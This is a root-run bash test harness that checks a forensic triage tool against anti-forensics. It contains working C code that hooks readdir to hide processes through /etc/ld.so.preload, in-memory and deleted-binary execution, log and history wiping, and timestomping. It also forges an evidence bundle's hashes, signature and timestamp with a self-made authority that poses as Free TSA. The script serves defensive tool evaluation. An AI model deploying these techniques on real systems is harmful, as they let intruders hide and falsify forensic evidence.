#!/usr/bin/env bash
# Experiment 5: hiding from the collection, and forging its result.
# Run as root on the "stack" image. Writes /root/results/e5/.
set -Eeuo pipefail
export HOSTVEIL_NO_SUDO=1
HV=/fx/.bin/hostveil
O=/root/results/e5; W=/root/w
rm -rf "$O" "$W"; mkdir -p "$O" "$W"

# A library that hides processes named fxhidden from anything reading /proc
# through libc, loaded into every program by /etc/ld.so.preload: how
# libprocesshider and its descendants work.
install -d /usr/local/lib/fx
cat > "$W/hide.c" <<'C'
#define _GNU_SOURCE
#include <dirent.h>
#include <dlfcn.h>
#include <stdio.h>
#include <string.h>
static int hidden(const char *d) {
  char p[300], b[64] = {0};
  if (d[0] < '0' || d[0] > '9') return 0;
  snprintf(p, sizeof p, "/proc/%s/comm", d);
  FILE *f = fopen(p, "r");
  if (!f) return 0;
  if (!fgets(b, sizeof b, f)) b[0] = 0;
  fclose(f);
  return strncmp(b, "fxhidden", 8) == 0;
}
#define HOOK(fn, ent) struct ent *fn(DIR *d) { \
  static struct ent *(*real)(DIR *); struct ent *e; \
  if (!real) real = dlsym(RTLD_NEXT, #fn); \
  while ((e = real(d)) && hidden(e->d_name)); \
  return e; }
HOOK(readdir, dirent)
HOOK(readdir64, dirent64)
C
gcc -shared -fPIC -O2 -o /usr/local/lib/fx/libfx.so "$W/hide.c" -ldl

# Three programs to find: hidden from ps, deleted while running, and never on
# disk at all.
cp /bin/sleep /opt/fxhidden; setsid /opt/fxhidden 3600 </dev/null >/dev/null 2>&1 &
cp /bin/sleep /opt/fxdeleted; setsid /opt/fxdeleted 3600 </dev/null >/dev/null 2>&1 &
setsid python3 -c 'import os
fd = os.memfd_create("fx"); os.write(fd, open("/bin/sleep","rb").read()); os.execv(f"/proc/self/fd/{fd}", ["fxmem", "3600"])' </dev/null >/dev/null 2>&1 &
sleep 3; rm -f /opt/fxdeleted
echo /usr/local/lib/fx/libfx.so > /etc/ld.so.preload
# shellcheck disable=SC2009 # ps is what is being tested
ps -e -o comm= | grep -c fxhidden > "$O/ps-sees-hidden" || true
pgrep -x sleep >/dev/null || true
sha256sum /bin/sleep | cut -d' ' -f1 > "$O/sleep.sha256"

# Traces of covering tracks.
: > /var/log/wtmp
ln -sf /dev/null /home/ops/.bash_history
printf '# nothing\n' > /etc/cron.d/fx-old; touch -d 2024-01-01 /etc/cron.d/fx-old

$HV triage --out "$O/bundle" >/dev/null 2>&1 || true
: > /etc/ld.so.preload
B=$O/bundle

# Sealing: the key never has to be on the collected host. Here it stands in
# for the analyst's machine.
$HV triage keygen --out "$W/analyst" >/dev/null
curl -fsS -o "$W/tsa-ca.pem" https://freetsa.org/files/cacert.pem
$HV triage seal --sign-key "$W/analyst.key" --tsa https://freetsa.org/tsr "$B" > "$O/seal.txt"
verify() { $HV triage verify --json "$@" || true; }
verify --pub-key "$W/analyst.pub" --tsa-ca "$W/tsa-ca.pem" "$B" > "$O/verify-intact.json"
openssl ts -verify -data "$B/manifest.json" -in "$B/manifest.tsr" -CAfile "$W/tsa-ca.pem" > "$O/openssl.txt" 2>&1 || true

# F1: change an artifact. F2: and fix its hash in the manifest. F3: and sign
# the new manifest with a key of one's own. F4: and timestamp it with an
# authority of one's own, which openssl makes in four commands.
edit() { printf 'x' > "$W/x"; chmod 600 "$1/artifacts/files/var/log/auth.log"; cat "$W/x" >> "$1/artifacts/files/var/log/auth.log"; }
rehash() {
  python3 - "$1" <<'PY'
import hashlib, json, os, sys
b = sys.argv[1]; p = b + "/manifest.json"; m = json.load(open(p))
for a in m["artifacts"]:
    if a["path"].endswith("var/log/auth.log"):
        d = open(b + "/" + a["path"], "rb").read(); a["sha256"] = hashlib.sha256(d).hexdigest(); a["size"] = len(d)
os.chmod(p, 0o600); json.dump(m, open(p, "w"), indent=2)
PY
}
for f in F1 F2 F3 F4; do cp -a "$B" "$W/$f"; edit "$W/$f"; done
for f in F2 F3 F4; do rehash "$W/$f"; done
$HV triage keygen --out "$W/intruder" >/dev/null
$HV triage seal --sign-key "$W/intruder.key" "$W/F3" >/dev/null
cat > "$W/ca.cnf" <<'CNF'
[req]
distinguished_name=dn
[dn]
[ext]
extendedKeyUsage=critical,timeStamping
[tsa]
default_tsa=t
[t]
serial=serial
default_policy=1.2.3.4
digests=sha256
signer_digest=sha256
accuracy=secs:1
ess_cert_id_alg=sha256
CNF
(
  cd "$W"; echo 01 > serial
  openssl req -x509 -newkey rsa:2048 -nodes -keyout fca.key -out fca.pem -subj "/CN=www.freetsa.org/O=Free TSA" -days 365 2>/dev/null
  openssl req -newkey rsa:2048 -nodes -keyout ftsa.key -out ftsa.csr -subj "/CN=www.freetsa.org/O=Free TSA" 2>/dev/null
  openssl x509 -req -in ftsa.csr -CA fca.pem -CAkey fca.key -CAcreateserial -days 365 -extfile ca.cnf -extensions ext -out ftsa.pem 2>/dev/null
  openssl ts -query -data F4/manifest.json -sha256 -cert -out q.tsq 2>/dev/null
  rm -f F4/manifest.tsr
  openssl ts -reply -queryfile q.tsq -signer ftsa.pem -inkey ftsa.key -chain fca.pem -config ca.cnf -out F4/manifest.tsr 2>/dev/null
)
for f in F1 F2 F3 F4; do
  verify "$W/$f" > "$O/$f-hash-only.json"
  verify --pub-key "$W/analyst.pub" "$W/$f" > "$O/$f-key.json"
  verify --tsa-ca "$W/tsa-ca.pem" "$W/$f" > "$O/$f-tsa.json"
done
$HV triage export --format case-uco --out "$O/case.jsonld" "$B"
echo e5_ok
